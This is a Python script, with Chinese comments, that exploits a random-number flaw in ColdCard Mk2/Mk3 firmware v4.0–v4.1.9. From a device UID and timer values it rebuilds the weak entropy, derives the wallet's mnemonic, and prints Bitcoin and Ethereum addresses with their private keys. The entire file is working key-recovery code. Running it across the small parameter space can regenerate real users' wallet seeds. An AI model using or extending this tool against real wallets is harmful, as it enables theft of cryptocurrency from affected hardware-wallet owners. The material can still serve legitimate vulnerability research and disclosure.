#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""漏洞钱包生成器 — 使用 ColdCard Mk2/Mk3 v4.0-v4.1.9 RNG 漏洞离线生成钱包。

用法:
  python gen_wallet.py                                    # 随机 uid, 默认参数
  python gen_wallet.py 0xBEEF 0 0 0 0 BIP84 24 0         # 指定全部参数
  python gen_wallet.py --random                           # 随机生成, 显示全部详细信息

参数 (按顺序):
  uid      : UID 低 32 位 (十六进制或十进制, 默认随机)
  sys/tr/ssr : SysTick, RTC_TR, RTC_SSR (默认 0)
  off      : rng call-history 偏移 (默认 0)
  path     : BIP84 / BIP44 / BIP49 (默认 BIP84)
  words    : 12 / 24 (默认 24)
  acct     : 账户号 (默认 0)
"""
import sys, os, hashlib, random

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.dirname(HERE))
from yasmar import coldcard_random_bytes
from bip32_derive import (BIP32Node, entropy_to_mnemonic, mnemonic_to_seed,
                          p2wpkh, base58check, _evm_keccak)


def sha256(b):
    return hashlib.sha256(b).digest()


def derive_wallet(uid, sys_val, tr_val, ssr_val, off, purpose, nwords, acct):
    raw = coldcard_random_bytes(32, uid, sys_val, tr_val, ssr_val, rng_offset=off)
    seed = sha256(raw)  # v4.0.0: sha256s (single)
    if nwords == 12:
        seed = seed[:16]
    mnemonic = entropy_to_mnemonic(seed)
    seedb = mnemonic_to_seed(mnemonic)
    root = BIP32Node.from_seed(seedb)

    def derive(p, acc):
        node = root.derive_path("m/%d'/0'/%d'/0/0" % (p, acc))
        pub = node.pubbytes
        fpb = hashlib.new('ripemd160', sha256(pub)).digest()
        priv = node.priv.to_bytes(32, "big")
        wif = base58check(b"\x80" + priv + b"\x01")
        if p == 49:
            fpb = hashlib.new('ripemd160',
                              hashlib.sha256(b'\x00\x14' + fpb).digest()).digest()
            addr = base58check(b'\x05' + fpb)
        elif p == 44:
            addr = base58check(b'\x00' + fpb)
        else:
            addr = p2wpkh(pub)
        return addr, priv.hex(), wif

    btc_addr, btc_priv, btc_wif = derive(purpose, acct)

    # ETH: m/44'/60'/{acct}'/0/0   (keccak, not BIP44 purpose)
    eth_node = root.derive_path("m/44'/60'/%d'/0/0" % acct)
    eth_ke = bytes.fromhex(_evm_keccak(eth_node.pubbytes)[2:])
    eth_priv = eth_node.priv.to_bytes(32, "big").hex()

    return {
        "uid": uid, "sys": sys_val, "tr": tr_val, "ssr": ssr_val,
        "off": off, "path": purpose, "nwords": nwords, "acct": acct,
        "mnemonic": " ".join(mnemonic) if isinstance(mnemonic, list) else mnemonic,
        "btc_addr": btc_addr,
        "btc_priv_hex": btc_priv,
        "btc_wif": btc_wif,
        "eth_addr": "0x" + eth_ke.hex(),
        "eth_priv_hex": eth_priv,
    }


def main():
    args = sys.argv[1:]

    if args and args[0] in ('-h', '--help'):
        print(__doc__)
        return

    if args and args[0] == '--random':
        args = []

    uid      = int(args[0], 0) if len(args) > 0 else random.randint(0, 0xFFFFFFFF)
    sys_val  = int(args[1])    if len(args) > 1 else 0
    tr_val   = int(args[2])    if len(args) > 2 else 0
    ssr_val  = int(args[3])    if len(args) > 3 else 0
    off      = int(args[4])    if len(args) > 4 else 0
    path_arg = args[5]         if len(args) > 5 else 'BIP84'
    nwords   = int(args[6])    if len(args) > 6 else 24
    acct     = int(args[7])    if len(args) > 7 else 0

    purpose = {'BIP84': 84, 'BIP44': 44, 'BIP49': 49}.get(path_arg, 84)

    w = derive_wallet(uid, sys_val, tr_val, ssr_val, off, purpose, nwords, acct)

    print("=" * 60)
    print("  uid=0x%08X  sys=%d  tr=%d  ssr=%d  offset=%d" %
          (w['uid'], w['sys'], w['tr'], w['ssr'], w['off']))
    print("  %s  %d words  account %d" % (path_arg, nwords, acct))
    print("=" * 60)
    print()
    print(" 助记词:")
    print("   %s" % w['mnemonic'])
    print()
    print(" %s 地址:" % path_arg)
    print("   %s" % w['btc_addr'])
    print(" WIF 私钥:")
    print("   %s" % w['btc_wif'])
    print(" HEX 私钥:")
    print("   %s" % w['btc_priv_hex'])
    print()
    print(" ETH 私钥 (m/44'/60'/%d'/0/0):" % acct)
    print("   %s" % w['eth_priv_hex'])


if __name__ == '__main__':
    main()
